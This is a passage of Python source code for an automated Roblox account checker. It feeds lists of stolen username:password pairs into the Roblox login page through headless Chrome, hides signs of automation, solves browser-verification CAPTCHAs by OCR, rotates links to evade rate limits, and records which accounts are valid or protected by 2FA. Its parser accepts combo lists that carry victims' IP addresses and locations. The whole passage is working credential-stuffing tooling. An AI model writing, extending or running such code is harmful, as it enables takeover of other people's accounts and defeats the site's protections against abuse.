        with _spin_lock:
            with open(SPIN_FILE, encoding="utf-8") as f:
                return json.load(f)
    except:
        return {}

def _save_spin_data(data):
    with _spin_lock:
        with open(SPIN_FILE, "w", encoding="utf-8") as f:
            json.dump(data, f, indent=2)

def _load_saved_jobs():
    try:
        if os.path.exists(SAVED_JOBS_FILE):
            with open(SAVED_JOBS_FILE, "r", encoding="utf-8") as f:
                return json.load(f)
    except: pass
    return {}

def _save_user_job(code: str, job_id: str, valid: list, invalid: list, error: list, total: int, vng: list = None, valid_cookie: list = None, email_2fa: list = None, cross_2fa: list = None, auth_2fa: list = None):
    with _saved_jobs_lock:
        data = _load_saved_jobs()
        entry = {
            "job_id":  job_id,
            "ts":      datetime.now().strftime("%d/%m/%Y %H:%M"),
            "total":   total,
            "valid":        valid,
            "invalid":      invalid,
            "error":        error,
            "vng":          vng or [],
            "valid_cookie": valid_cookie or [],
            "email_2fa":    email_2fa or [],
            "cross_2fa":    cross_2fa or [],
            "auth_2fa":     auth_2fa or [],
        }
        user_data = data.get(code, {"last_job_id": None, "history": []})
        user_data["last_job_id"] = job_id
        history = user_data.get("history", [])
        history.insert(0, entry)
        user_data["history"] = history[:10]  # max 10 history
        data[code] = user_data
        try:
            with open(SAVED_JOBS_FILE, "w", encoding="utf-8") as f:
                json.dump(data, f, ensure_ascii=False)
        except: pass


def _load_saved_cookie_jobs():
    try:
        if os.path.exists(SAVED_COOKIE_JOBS_FILE):
            with open(SAVED_COOKIE_JOBS_FILE, "r", encoding="utf-8") as f:
                return json.load(f)
    except: pass
    return {}

def _save_user_cookie_job(code: str, job_id: str, valid: list, invalid: list, total: int):
    with _saved_cookie_jobs_lock:
        data = _load_saved_cookie_jobs()
        entry = {
            "job_id": job_id,
            "ts":     datetime.now().strftime("%d/%m/%Y %H:%M"),
            "total":  total,
            "valid":  valid,
            "invalid": invalid,
        }
        user_data = data.get(code, {"history": []})
        history = user_data.get("history", [])
        history.insert(0, entry)
        user_data["history"] = history[:10]
        data[code] = user_data
        try:
            with open(SAVED_COOKIE_JOBS_FILE, "w", encoding="utf-8") as f:
                json.dump(data, f, ensure_ascii=False)
        except: pass


def _load_ava_jobs() -> dict:
    try:
        if os.path.exists(SAVED_AVA_JOBS_FILE):
            with open(SAVED_AVA_JOBS_FILE, "r", encoding="utf-8") as f:
                return json.load(f)
    except Exception:
        pass
    return {}

def _save_ava_job(code: str, job_id: str, results: list, total: int):
    with _saved_ava_jobs_lock:
        data = _load_ava_jobs()
        history = data.get(code, [])
        history.insert(0, {"job_id": job_id, "ts": datetime.now().strftime("%d/%m/%Y %H:%M"),
                            "total": total, "results": results})
        data[code] = history[:30]
        try:
            with open(SAVED_AVA_JOBS_FILE, "w", encoding="utf-8") as f:
                json.dump(data, f, ensure_ascii=False)
        except Exception:
            pass


# ══════════════════════════════════════════════════════════════
#  SELENIUM HELPERS
# ══════════════════════════════════════════════════════════════

def make_driver():
    import tempfile, shutil
    tmp_dir = tempfile.mkdtemp(prefix="rbx_chrome_")
    opts = Options()
    opts.page_load_strategy = "none"
    opts.add_argument(f"--user-data-dir={tmp_dir}")
    opts.add_argument("--window-size=1024,768")
    opts.add_argument("--disable-blink-features=AutomationControlled")
    opts.add_argument("--disable-dev-shm-usage")
    opts.add_argument("--no-sandbox")
    opts.add_argument("--disable-gpu")
    opts.add_argument("--disable-software-rasterizer")
    opts.add_argument("--log-level=3")
    opts.add_argument("--mute-audio")
    opts.add_experimental_option("prefs", {
        "profile.default_content_setting_values.notifications": 2,
        "profile.default_content_setting_values.media_stream": 2,
        "profile.default_content_settings.popups": 2,
    })
    opts.add_experimental_option("excludeSwitches", ["enable-automation", "enable-logging"])
    svc = Service(CHROME_DRIVER_PATH)
    if os.name == "nt":
        svc.creation_flags = 0x08000000
    drv = webdriver.Chrome(service=svc, options=opts)
    drv.set_page_load_timeout(20)
    drv._rbx_tmp_dir = tmp_dir   # simpan path untuk dihapus saat close
    return drv


def close_driver(drv):
    import shutil
    tmp = getattr(drv, "_rbx_tmp_dir", None)
    try: drv.quit()
    except: pass
    if tmp:
        try: shutil.rmtree(tmp, ignore_errors=True)
        except: pass


def _auto_cleanup_loop():
    """Hapus sisa folder Chrome temp setiap 30 menit (jaga-jaga kalau close_driver gagal)."""
    import shutil, glob, tempfile
    TEMP = tempfile.gettempdir()
    while True:
        time.sleep(1800)  # 30 menit
        now = time.time()
        # Hapus folder rbx_chrome_* yang lebih dari 10 menit
        for folder in glob.glob(os.path.join(TEMP, "rbx_chrome_*")):
            try:
                if os.path.isdir(folder) and (now - os.path.getmtime(folder)) > 600:
                    shutil.rmtree(folder, ignore_errors=True)
            except: pass
        # Hapus scoped_dir* / .org.chromium* lama (Chrome crash leftovers)
        for pattern in ["scoped_dir*", ".org.chromium.*", "chrome_*"]:
            for folder in glob.glob(os.path.join(TEMP, pattern)):
                try:
                    if os.path.isdir(folder) and (now - os.path.getmtime(folder)) > 3600:
                        shutil.rmtree(folder, ignore_errors=True)
                except: pass

threading.Thread(target=_auto_cleanup_loop, daemon=True).start()


def get_ps(driver):
    try:
        return {
            "url":  driver.current_url.lower(),
            "body": driver.find_element(By.TAG_NAME, "body").text.lower()
        }
    except:
        try: return {"url": driver.current_url.lower(), "body": ""}
        except: return None


def fill_input(driver, el, text):
    try:
        driver.execute_script("""
            arguments[0].scrollIntoView({block:'center'}); arguments[0].click();
            var s = Object.getOwnPropertyDescriptor(window.HTMLInputElement.prototype, 'value').set;
            s.call(arguments[0], arguments[1]);
            arguments[0].dispatchEvent(new Event('input',  {bubbles:true}));
            arguments[0].dispatchEvent(new Event('change', {bubbles:true}));
        """, el, text)
        return True
    except:
        try: el.clear(); el.send_keys(text); return True
        except: return False


def quick_detect(pg, base_url, base_body):
    if not pg: return None, None, {}
    url  = pg.get("url", "")
    body = pg.get("body", "")

    if any(k in body for k in [
        "please solve this challenge", "so we know you are a real person", "arkose",
        "match this", "use the arrows to move", "standing on the same icon",
    ]):
        return "CAPTCHA", "Captcha muncul", {}
    if any(k in body for k in [
        "too many attempts", "too many requests", "rate limit",
        "try again later", "please wait a bit", "429"
    ]):
        return "RATE_LIMIT", "Too many requests", {}
    if any(k in body for k in ["an unknown error occurred", "something went wrong"]):
        return "UNKNOWN_ERR", "Unknown error", {}
    if "securitynotification" in url:
        return "INVALID", "Security Notification", {}
    if any(k in body for k in [
        "incorrect username or password", "incorrect email or password",
        "email or password is incorrect", "username or password is incorrect"
    ]):
        return "INVALID", "Password salah", {}
    if any(k in body for k in ["log in with vng", "login with vng", "sign in with vng",
                                "created with vng", "through vng", "vng game"]):
        return "VNG", "Akun VNG", {}
    for kw in ["banned", "suspended", "account locked", "account disabled", "terminated"]:
        if kw in body: return "INVALID", f"Akun {kw}", {}
    if any(k in body for k in [
        "suspicious activity", "credentials may have been compromised",
        "temporarily locked", "recover your account to regain access"
    ]):
        return "INVALID", "resetpw (akun terkunci)", {}
    # Enhanced Protection Program — Roblox nolak login dari device/browser yang nggak
    # dikenali (checker selalu pakai profile Chrome baru tiap run, jadi selalu keliatan
    # "device baru" kalau fitur ini aktif di akun).
    if any(k in body for k in [
        "enhanced protection program", "new or unrecognized devices",
        "unrecognized devices cannot", "consider unenrolling to continue",
        "program perlindungan tingkat lanjut", "perangkat yang tidak dikenali",
        "perangkat yang tidak dikenal",
    ]):
        return "INVALID", "Enhanced Protection Program (device tidak dikenali)", {}
    # Akun hanya punya passkey, tidak ada password → tetap VALID
    if any(k in body for k in [
        "your account only has a passkey set up",
        "passkey set up for sign-in",
        "only has a passkey",
        "sign in with your passkey or recover your account",
    ]):
        return "VALID", "Passkey Only", {}
    # Cross-device / "Use your device" / 2-Step via mobile app
    if any(k in body for k in [
        # English
        "use your device",
        "use this device",
        "open roblox on your",
        "open the roblox app on your",
        "open the roblox mobile app",
        "open the roblox app from your",
        "tap approve",
        "check your device",
        "approve from your device",
        "allow from your device",
        "approve or deny",
        "approve or deny this",
        "cross-device",
        "cross device",
        "sent a notification to your",
        "verify from another device",
        "continue on your device",
        "confirm on your device",
        "login notification",
        "approve this login",
        "new login attempt",
        "a new sign-in attempt",
        "someone is trying to sign in",
        # Indonesian — frasa yang SPESIFIK ke halaman device-auth, bukan 2FA biasa
        "buka aplikasi roblox dari ponsel",
        "buka aplikasi roblox dari",
        "menyetujui atau menolak upaya",
        "upaya login baru",
        "upaya masuk baru",
        "notifikasi login",
        "setujui dari perangkat",
        "ketuk setujui",
    ]):
        return "VALID", "Cross-Device Auth", {}
    if url != base_url and len(url) > 15 and "login" not in url and "securitynotification" not in url:
        return "VALID", "Login berhasil", {}
    twofa_kw = [
        "enter the code we just sent", "enter 6-digit code", "trust this device for 30",
        "use another verification method", "2-step verification", "two-step verification",
        "authenticator app", "new device detected", "passkey",
        "verify your identity", "confirm it's you",
    ]
    if any(k in body and k not in base_body for k in twofa_kw):
        return "VALID", "2FA", {"is_2fa": True}
    return None, None, {}


def _clear_browser_state(driver):
    """Clear cookies, localStorage, sessionStorage tanpa close driver."""
    try:
        driver.delete_all_cookies()
        driver.execute_script("""
            localStorage.clear();
            sessionStorage.clear();
            if (window.indexedDB) {
                var dbs = await indexedDB.databases();
                dbs.forEach(db => indexedDB.deleteDatabase(db.name));
            }
        """)
    except:
        pass


def get_2fa_methods(driver):
    METHOD_MAP = [
        ("google authenticator", "Authenticator App"),
        ("authenticator app",    "Authenticator App"),
        ("security key",         "Security Key"),
        ("backup code",          "Backup Code"),
        ("recovery code",        "Backup Code"),
        ("phone number",         "Phone"),
        ("text message",         "SMS"),
        ("passkey",              "Passkey"),
        ("use your device",      "CrossDevice"),
        ("use this device",      "CrossDevice"),
        ("authenticator",        "Authenticator App"),
        ("email",                "Email"),
    ]
    def _parse(body):
        out = []; seen = set()
        for kw, label in METHOD_MAP:
            if kw in body and label not in seen:
                out.append(label); seen.add(label)
        return out

    time.sleep(0.3)
    clicked = False
    for by, sel in [
        (By.LINK_TEXT,         "Use another verification method"),
        (By.PARTIAL_LINK_TEXT, "another verification method"),
        (By.XPATH,             "//*[contains(text(),'Use another verification method')]"),
        (By.XPATH,             "//*[contains(text(),'Use another verification')]"),
    ]:
        try:
            el = WebDriverWait(driver, 2, poll_frequency=0.1).until(
                EC.element_to_be_clickable((by, sel))
            )
            driver.execute_script("arguments[0].click();", el)
            clicked = True; break
        except: continue

    if not clicked:
        try:
            clicked = bool(driver.execute_script("""
                var kws = ['use another verification method','use another verification'];
                var all = document.querySelectorAll('a,button,span,p,div,label,li');
                for (var i = 0; i < all.length; i++) {
                    var t = (all[i].innerText||all[i].textContent||'').trim().toLowerCase();
                    for (var k = 0; k < kws.length; k++) {
                        if (t.indexOf(kws[k]) === 0) {
                            all[i].dispatchEvent(new MouseEvent('click',{bubbles:true,cancelable:true}));
                            return true;
                        }
                    }
                }
                return false;
            """))
        except: pass

    if not clicked:
        return "Gagal deteksi 2FA"

    time.sleep(1.5)
    try:
        body = driver.find_element(By.TAG_NAME, "body").text.lower()
    except:
        return "Gagal deteksi 2FA"

    methods = _parse(body)
    return ", ".join(methods) if methods else "Gagal deteksi 2FA"


def _solve_eggywall(driver):
    """Solve EggyWall — screenshot elemen captcha langsung via Selenium, lalu OCR teks biru."""
    try:
        from PIL import Image, ImageChops, ImageEnhance, ImageFilter
        import pytesseract, base64 as _b64
        pytesseract.pytesseract.tesseract_cmd = r"C:\Program Files\Tesseract-OCR\tesseract.exe"
    except ImportError:
        return False

    def _ocr_blue(img):
        """Isolasi teks biru dari gambar lalu OCR. Return string alphanumeric atau ''."""
        img = img.convert("RGB")
        r_ch, g_ch, b_ch = img.split()
        import numpy as np
        r_arr = np.array(r_ch, dtype=np.int16)
        g_arr = np.array(g_ch, dtype=np.int16)
        b_arr = np.array(b_ch, dtype=np.int16)

        # Pixel biru/cyan: B jauh lebih besar dari R, dan B cukup terang
        blue_mask = ((b_arr - r_arr > 35) & (b_arr > 80)).astype(np.uint8) * 255
        from PIL import Image as _Img
        mask_img = _Img.fromarray(blue_mask, mode="L")

        # Perbesar 4x supaya OCR lebih akurat
        w, h = mask_img.size
        mask_big = mask_img.resize((w * 4, h * 4), _Img.NEAREST)

        # Invert: teks putih di latar hitam → lebih mudah untuk OCR
        mask_inv = mask_big.point(lambda p: 255 - p)

        text = pytesseract.image_to_string(
            mask_inv,
            config="--psm 7 --oem 3 -c tessedit_char_whitelist=abcdefghijklmnopqrstuvwxyz0123456789"
        ).strip().lower()
        return "".join(c for c in text if c.isalnum())

    try:
        img = None

        # Method 1 (terbaik): Screenshot elemen captcha langsung via Selenium
        # — tidak perlu download URL, tidak ada masalah CORS/cookie/block
        try:
            selectors = [
                "img:not([src*='logo']):not([src*='icon'])",
                "canvas",
                ".captcha img", ".captcha-image", "[class*='captcha'] img",
                "[class*='challenge'] img", "img",
            ]
            for sel in selectors:
                try:
                    els = driver.find_elements(By.CSS_SELECTOR, sel)
                    for el in els:
                        w = el.size.get("width", 0)
                        h = el.size.get("height", 0)
                        if w < 60 or h < 20:
                            continue
                        png = el.screenshot_as_png
                        if png and len(png) > 500:
                            img = Image.open(io.BytesIO(png)).convert("RGB")
                            break
                except:
                    pass
                if img:
                    break
        except:
            pass

        # Method 2: Canvas toDataURL via JS
        if not img:
            try:
                b64 = driver.execute_script("""
                    var cvs = document.querySelectorAll('canvas');
                    for (var i=0;i<cvs.length;i++){
                        try{ return cvs[i].toDataURL('image/png').split(',')[1]; }catch(e){}
                    }
                    return null;
                """)
                if b64:
                    img = Image.open(io.BytesIO(_b64.b64decode(b64))).convert("RGB")
            except:
                pass

        # Method 3: Ambil src img terbesar lalu download
        if not img:
            try:
                captcha_url = driver.execute_script("""
                    var imgs = document.querySelectorAll('img');
                    var best = null, bestA = 0;
                    for (var i=0;i<imgs.length;i++){
                        var s = imgs[i].src || '';
                        if (!s.startsWith('http')) continue;
                        var sl = s.toLowerCase();
                        if (sl.indexOf('logo')>=0||sl.indexOf('icon')>=0||sl.indexOf('favicon')>=0) continue;
                        var a = (imgs[i].offsetWidth||50)*(imgs[i].offsetHeight||50);
                        if (a > bestA){ bestA=a; best=s; }
                    }
                    return best;
                """)
                if captcha_url and captcha_url.startswith("http"):
                    ck  = {c["name"]: c["value"] for c in driver.get_cookies()}
                    hd  = {"User-Agent": "Mozilla/5.0", "Referer": driver.current_url}
                    r   = _rq.get(captcha_url, cookies=ck, headers=hd, verify=False, timeout=8)
                    if r.ok and len(r.content) > 200:
                        img = Image.open(io.BytesIO(r.content)).convert("RGB")
            except:
                pass

        # Method 4: Full-page screenshot lalu crop area captcha
        if not img:
            try:
                png = driver.get_screenshot_as_png()
                full = Image.open(io.BytesIO(png)).convert("RGB")
                W, H = full.size
                # Crop tengah halaman (biasanya captcha ada di sini)
                img = full.crop((W // 6, H // 4, W * 5 // 6, H * 3 // 4))
            except:
                pass

        if not img:
            return False

        code = _ocr_blue(img)
        if len(code) < 3:
            return False

        # Isi input field
        inp = WebDriverWait(driver, 6, poll_frequency=0.15).until(
            EC.presence_of_element_located((By.CSS_SELECTOR,
                "input[placeholder], input[type='text'], input:not([type='hidden'])"
            ))
        )
        inp.clear()
        inp.send_keys(code)
        time.sleep(0.3)

        # Klik tombol Verify — cari by teks dulu, fallback ke button pertama
        clicked = False
        try:
            verify_btn = WebDriverWait(driver, 4, poll_frequency=0.1).until(
                EC.element_to_be_clickable((By.XPATH,
                    "//button[translate(normalize-space(.),'abcdefghijklmnopqrstuvwxyz',"
                    "'ABCDEFGHIJKLMNOPQRSTUVWXYZ')='VERIFY'] | "
                    "//button[contains(translate(normalize-space(.),'abcdefghijklmnopqrstuvwxyz',"
                    "'ABCDEFGHIJKLMNOPQRSTUVWXYZ'),'VERIF')]"
                ))
            )
            driver.execute_script("arguments[0].click();", verify_btn)
            clicked = True
        except:
            pass
        if not clicked:
            try:
                driver.execute_script("arguments[0].click();",
                    driver.find_element(By.CSS_SELECTOR, "button"))
                clicked = True
            except:
                pass
        if not clicked:
            inp.send_keys(Keys.RETURN)

        # Tunggu EggyWall hilang
        try:
            WebDriverWait(driver, 12, poll_frequency=0.3).until(
                lambda d: not any(k in (d.page_source or "").lower()
                                  for k in ["eggywall", "browser verification"])
            )
        except:
            time.sleep(3)
        return True
    except:
        return False


def _read_eggy_config(link: str) -> str:
    """Baca kode EggyWall dari file config tanpa perlu restart server."""
    try:
        config_path = os.path.join(os.path.dirname(os.path.abspath(__file__)), "eggy_config.json")
        if not os.path.exists(config_path):
            return ""
        with open(config_path, "r", encoding="utf-8") as f:
            config = json.load(f)
        print(f"🔍 [EggyWall] Lookup link: {link}")
        print(f"🔍 [EggyWall] Config keys: {list(config.keys())}")
        # Exact match dulu
        code = config.get(link, "")
        # Fallback: partial match (hostname + path cocok)
        if not code:
            for key, val in config.items():
                if key.split("?")[0] in link or link.split("?")[0] in key:
                    code = val
                    print(f"📝 [EggyWall] Partial match: {key} → {code}")
                    break
        if code:
            print(f"✅ [EggyWall] Kode dipakai: {code}")
        else:
            print(f"❌ [EggyWall] Tidak ada kode di config untuk link ini, fallback OCR")
        return code
    except Exception as e:
        print(f"⚠️  [EggyWall] Error baca config: {e}")
        return ""


def _solve_eggywall_static(driver, code: str) -> bool:
    """Isi kolom 'enter text' EggyWall dengan kode statis dari file config, klik tombol Verify."""
    try:
        if not code:
            print("⚠️  [EggyWall] Kode kosong, skip")
            return False

        # Cari input field "enter text"
        inp = None
        for sel in [
            "input[placeholder*='enter text' i]",
            "input[placeholder*='enter' i]",
            "input[type='text']",
            "textarea",
            "input:not([type='hidden']):not([type='checkbox']):not([type='radio'])",
        ]:
            try:
                els = driver.find_elements(By.CSS_SELECTOR, sel)
                for el in els:
                    if el.is_displayed() and el.is_enabled():
                        inp = el
                        print(f"✅ [EggyWall] Input field ditemukan: {sel}")
                        break
            except Exception:
                pass
            if inp:
                break

        if not inp:
            print("❌ [EggyWall] Input field tidak ditemukan")
            return False

        # Isi kode
        try:
            inp.click()
            time.sleep(0.2)
            inp.clear()
            time.sleep(0.1)
            inp.send_keys(code)
            print(f"✅ [EggyWall] Kode '{code}' sudah diisi")
            time.sleep(0.5)
        except Exception as e:
            print(f"❌ [EggyWall] Gagal isi input: {e}")
            return False

        # Klik tombol Verify/Enter — cari yang teksnya "verify" atau "enter"
        clicked = False
        for sel in ["button", "input[type='submit']", "input[type='button']"]:
            try:
                els = driver.find_elements(By.CSS_SELECTOR, sel)
                for el in els:
                    txt = (el.text or el.get_attribute("value") or "").strip().lower()
                    if any(k in txt for k in ["verify", "enter", "submit"]) and el.is_displayed():
                        print(f"🔘 [EggyWall] Klik tombol: {txt}")
                        driver.execute_script("arguments[0].click();", el)
                        clicked = True
                        break
            except Exception as e:
                print(f"⚠️  [EggyWall] Error cari tombol {sel}: {e}")
            if clicked:
                break

        if not clicked:
            # Fallback: klik button biru (kemungkinan button pertama yang visible)
            try:
                btns = driver.find_elements(By.CSS_SELECTOR, "button")
                for el in btns:
                    if el.is_displayed():
                        print(f"🔘 [EggyWall] Klik fallback button")
                        driver.execute_script("arguments[0].click();", el)
                        clicked = True
                        break
            except Exception as e:
                print(f"⚠️  [EggyWall] Fallback gagal: {e}")

        if not clicked:
            print("⚠️  [EggyWall] Tombol tidak ditemukan, coba ENTER key")
            inp.send_keys(Keys.RETURN)

        # Tunggu EggyWall hilang
        try:
            WebDriverWait(driver, 12, poll_frequency=0.3).until(
                lambda d: not any(k in (d.page_source or "").lower()
                                  for k in ["eggywall", "browser verification"])
            )
        except Exception:
            time.sleep(3)
        return True
    except Exception:
        return False


def check_account(username, password, ip, max_wait=70, max_retry=4, target_link=None, reuse_driver=None):
    if target_link is None:
        target_link = TARGET_LINK
    MAX_CAP  = 1; cap = 0
    total_att = max(1, max_retry)
    attempt  = 0; result = None; msg = None; method = ""
    should_close_driver = True

    if reuse_driver is not None:
        should_close_driver = False

    # Rotasi link saat retry: tiap attempt pakai link berikutnya, skip link yang kena rate-limit
    active_links = _get_active_links()
    try:
        _start_idx = active_links.index(target_link)
    except ValueError:
        _start_idx = 0

    while attempt < total_att:
        if result in ["VALID", "INVALID", "ERROR", "VNG"]: break
        # Refresh active list tiap attempt supaya link yang udah cooldown bisa balik
        active_links = _get_active_links()
        link = active_links[(_start_idx + attempt) % len(active_links)]
        try:
            if reuse_driver is not None:
                driver = reuse_driver
                _clear_browser_state(driver)
            else:
                driver = make_driver()
            # Link D & F: matikan load gambar/font supaya halamannya lebih cepat
            # kebuka (link lain tetap tampilkan gambar/font seperti biasa).
            try:
                driver.execute_cdp_cmd('Network.enable', {})
                driver.execute_cdp_cmd('Network.setBlockedURLs', {
                    'urls': [
                        '*.jpg', '*.jpeg', '*.png', '*.gif', '*.webp', '*.svg', '*.ico', '*.bmp',
                        '*.woff', '*.woff2', '*.ttf', '*.otf', '*.eot',
                    ] if link == LINK_D else []
                })
            except: pass
            try: driver.get(link)
            except: pass

            # Link yang bukan halaman login langsung: klik tombol "Log In" dulu
            _NEEDS_LOGIN_CLICK = {LINK_D}
            if link in _NEEDS_LOGIN_CLICK:
                # Tunggu page load 100% (readyState complete) dulu
                try:
                    WebDriverWait(driver, 20, poll_frequency=0.25).until(
                        lambda d: d.execute_script("return document.readyState") == "complete"
                    )
                except:
                    time.sleep(1)
                # Lalu tunggu elemen "Log In" muncul di DOM
                try:
                    WebDriverWait(driver, 8, poll_frequency=0.2).until(
                        lambda d: d.execute_script("""
                            var els = document.querySelectorAll('a, button');
                            for (var i=0;i<els.length;i++){
                                var t=(els[i].innerText||'').trim().toLowerCase();
                                if(t==='log in'||t==='login')return true;
                            }
                            return false;
                        """)
                    )
                except:
                    pass

                clicked = False
                # Percobaan 1: JS click dengan dispatchEvent (works di React)
                try:
                    clicked = driver.execute_script("""
                        var els = document.querySelectorAll('a, button');
                        for (var i=0;i<els.length;i++){
                            var t=(els[i].innerText||els[i].textContent||'').trim().toLowerCase();
                            if(t==='log in'||t==='login'){
                                els[i].dispatchEvent(new MouseEvent('click',{bubbles:true,cancelable:true}));
                                return true;
                            }
                        }
                        return false;
                    """)
                except:
                    pass

                # Percobaan 2: Selenium click via XPath
                if not clicked:
                    try:
                        el = WebDriverWait(driver, 5, poll_frequency=0.1).until(
                            EC.element_to_be_clickable((By.XPATH,
                                "//a[contains(@href,'login') and not(contains(@href,'returnUrl'))] | "
                                "//a[translate(normalize-space(.),'abcdefghijklmnopqrstuvwxyz','ABCDEFGHIJKLMNOPQRSTUVWXYZ')='LOG IN'] | "
                                "//button[translate(normalize-space(.),'abcdefghijklmnopqrstuvwxyz','ABCDEFGHIJKLMNOPQRSTUVWXYZ')='LOG IN']"
                            ))
                        )
                        driver.execute_script("arguments[0].scrollIntoView();", el)
                        driver.execute_script("arguments[0].click();", el)
                        clicked = True
                    except:
                        pass

                # Percobaan 3 (last resort): navigasi langsung ke halaman login domain yang sama
                if not clicked:
                    try:
                        from urllib.parse import urlparse
                        _p = urlparse(link)
                        driver.get(f"{_p.scheme}://{_p.netloc}/login")
                        time.sleep(0.5)
                    except:
                        pass
                else:
                    try:
                        WebDriverWait(driver, 8, poll_frequency=0.1).until(
                            lambda d: "login" in d.current_url.lower()
                        )
                    except:
                        time.sleep(0.5)

            # Tunggu body bener-bener kebaca dulu (page_load_strategy="none" bikin get_ps bisa nangkep halaman kosong)
            try:
                WebDriverWait(driver, 8, poll_frequency=0.15).until(
                    lambda d: len((d.find_element(By.TAG_NAME, "body").text or "").strip()) > 20
                )
            except:
                pass
            pg = get_ps(driver)

            # "Verifying browser..." — auto-resolve spinner (mirip Cloudflare browser check), tunggu sampai hilang
            if pg and any(k in pg.get("body","").lower() for k in [
                "verifying browser", "verifying your browser", "just a moment",
            ]):
                try:
                    WebDriverWait(driver, 20, poll_frequency=0.3).until(
                        lambda d: not any(k in (d.find_element(By.TAG_NAME, "body").text or "").lower()
                                          for k in ["verifying browser", "verifying your browser", "just a moment"])
                    )
                except:
                    time.sleep(5)
                pg = get_ps(driver)  # refresh setelah verifying selesai

            # EggyWall Browser Verification — static code (KI/BZ) atau OCR (lainnya)
            if pg and any(k in pg.get("body","").lower() for k in [
                "eggywall", "browser verification", "enter the blue text", "blue text shown",
                "enter text",
            ]):
                static_code = _read_eggy_config(link)
                if static_code:
                    solved = _solve_eggywall_static(driver, static_code)
                else:
                    solved = _solve_eggywall(driver)
                if not solved:
                    attempt += 1;
                    if should_close_driver: close_driver(driver)
                    driver = None
                    if attempt >= total_att: result, msg = "ERROR", "EggyWall verification gagal"
                    continue
                time.sleep(1)
                pg = get_ps(driver)  # refresh setelah solve

            if pg and any(k in pg.get("body","") for k in ["please solve this challenge"]):
                cap += 1; attempt += 1
                if should_close_driver: close_driver(driver)
                if cap >= MAX_CAP: result, msg = "ERROR", f"Captcha {cap}x"; break
                continue

            try:
                u_box = WebDriverWait(driver, 80, poll_frequency=0.1).until(
                    EC.presence_of_element_located((By.NAME, "username")))
                p_box = driver.find_element(By.NAME, "password")
            except:
                if should_close_driver: close_driver(driver)
                result, msg = "ERROR", "Form tidak muncul (timeout 80s)"; break

            fill_input(driver, u_box, username)
            fill_input(driver, p_box, password)
            binfo = driver.execute_script(
                "return {url:window.location.href.toLowerCase(),"
                "body:document.body.innerText.toLowerCase()};")
            base_url  = binfo.get("url", TARGET_LINK.lower())
            base_body = binfo.get("body", "")

            try: driver.execute_script("arguments[0].click();",
                 driver.find_element(By.ID, "login-button"))
            except:
                try: p_box.send_keys(Keys.RETURN)
                except: pass

            time.sleep(0.2)
            deadline = time.time() + max_wait
            detected = False

            while time.time() < deadline:
                pg = get_ps(driver)
                if not pg: time.sleep(0.05); continue
                res, msgg, extra = quick_detect(pg, base_url, base_body)
                if res == "CAPTCHA":
                    cap += 1
                    if cap >= MAX_CAP: result, msg = "ERROR", f"Captcha {cap}x"; detected = True
                    break
                elif res == "RATE_LIMIT":
                    _mark_link_limited(link)
                    break
                elif res == "UNKNOWN_ERR":
                    if should_close_driver: close_driver(driver)
                    driver = None
                    attempt += 1
                    if attempt >= total_att:
                        result, msg = "ERROR", "Unknown error 2x"
                    detected = True; break
                elif res == "VALID":
                    result = "VALID"
                    if extra.get("is_2fa"):
                        method = get_2fa_methods(driver)
                        msg = f"2FA ({method})"
                    else:
                        method = ""; msg = msgg
                    detected = True; break
                elif res == "INVALID":
                    result = "INVALID"; msg = msgg; detected = True; break
                elif res == "VNG":
                    result = "VNG"; msg = msgg; detected = True; break
                time.sleep(0.05)

            attempt += 1
            if result == "VALID":
                if should_close_driver: close_driver(driver)
                break
            if not detected and result not in ["VALID", "INVALID", "ERROR"]:
                try:
                    final_url  = driver.current_url.lower()
                    final_body = driver.find_element(By.TAG_NAME,"body").text.lower()
                except: final_url = ""; final_body = ""
                if should_close_driver: close_driver(driver)
                if attempt < total_att: continue
                if final_url and final_url != base_url and "login" not in final_url:
                    result, msg = "VALID", "Redirect fallback"
                elif any(k in final_body for k in ["incorrect username or password"]):
                    result, msg = "INVALID", "Login gagal"
                elif any(k in final_body for k in ["log in with vng", "login with vng", "created with vng", "through vng"]):
                    result, msg = "VNG", "Akun VNG"
                elif any(k in final_body for k in ["too many requests", "too many attempts", "rate limit"]):
                    _mark_link_limited(link)
                    result, msg = "ERROR", "Too many requests"
                else:
                    result, msg = "ERROR", f"Timeout {max_wait}s (link: {link.split('/')[2]})"
                break
            break

        except Exception as e:
            attempt += 1
            if should_close_driver:
                try: close_driver(driver)
                except: pass
            if attempt < total_att: continue
            result, msg = "ERROR", str(e)[:80]; break
        finally:
            if result in ["VALID", "INVALID", "ERROR"]:
                if should_close_driver:
                    try: close_driver(driver)
                    except: pass

    return result or "ERROR", msg or "Unknown", method


# ══════════════════════════════════════════════════════════════
#  FORMAT AUTO-CONVERTER
# ══════════════════════════════════════════════════════════════

def parse_accounts_auto(raw_lines):
    """Terima berbagai format, output list of (user, pass, ip)."""
    accounts = []
    block = {}

    def _flush(b):
        if b.get("u") and b.get("p"):
            accounts.append((b["u"], b["p"], b.get("ip", "0.0.0.0")))

    # Keyword metadata yang bukan akun — skip saat block mode
    _META = {"country","city","state","states","postal","zip","asn","organisation",
              "organization","isp","region","continent","timezone","latitude","longitude",
              "lat","lon","type","proxy","ip address","ipaddress"}

    for raw in raw_lines:
        line = raw.strip()
        # Skip separator lines (────, ====, dll)
        if line and all(c in '─━=—-─ ' for c in line) and len(line) > 5:
            continue
        if not line or line.startswith("#"):
            if not line and block:        # baris kosong = akhir blok
                _flush(block); block = {}
            continue
        low = line.lower()
        # Blok format hasil checker: USN : / PW : / IP :
        _val = line.split(":", 1)[1].strip() if ":" in line else ""
        if re.match(r'^usn\s*:', low):
            _flush(block); block = {"u": _val}; continue
        if re.match(r'^pw\s*:', low) and block:
            block["p"] = _val; continue
        if re.match(r'^ip\s*:', low) and block:
            block["ip"] = _val.split()[0] if _val else "0.0.0.0"; continue
        if re.match(r'^(status|2fa|uid|robux|premium|method)\s*:', low) and block:
            continue  # metadata checker result, skip
        # Blok format: Username: / Password: / IP: / IP Address:
        if low.startswith("username:"):
            _flush(block); block = {"u": line.split(":", 1)[1].strip()}; continue
        if low.startswith("password:") and block:
            block["p"] = line.split(":", 1)[1].strip(); continue
        if (low.startswith("ip address:") or low.startswith("ip:")) and block:
            block["ip"] = line.split(":", 1)[1].strip().split()[0]; continue
        # Jika sedang dalam block mode, skip semua metadata lain
        if block:
            key = low.split(":")[0].strip() if ":" in low else ""
            if key in _META or key in {"country","city","state","states","postal"}:
                continue
            # Field tidak dikenal dalam blok → tetap skip, jangan parse sebagai akun
            continue
        _flush(block); block = {}
        # Hapus prefix angka: "1. ", "2) ", "3- "
        line = re.sub(r"^\s*\d+[\.\)\-]\s*", "", line).strip()
        if not line:
            continue
        # user:pass:ip  /  user:pass
        if ":" in line:
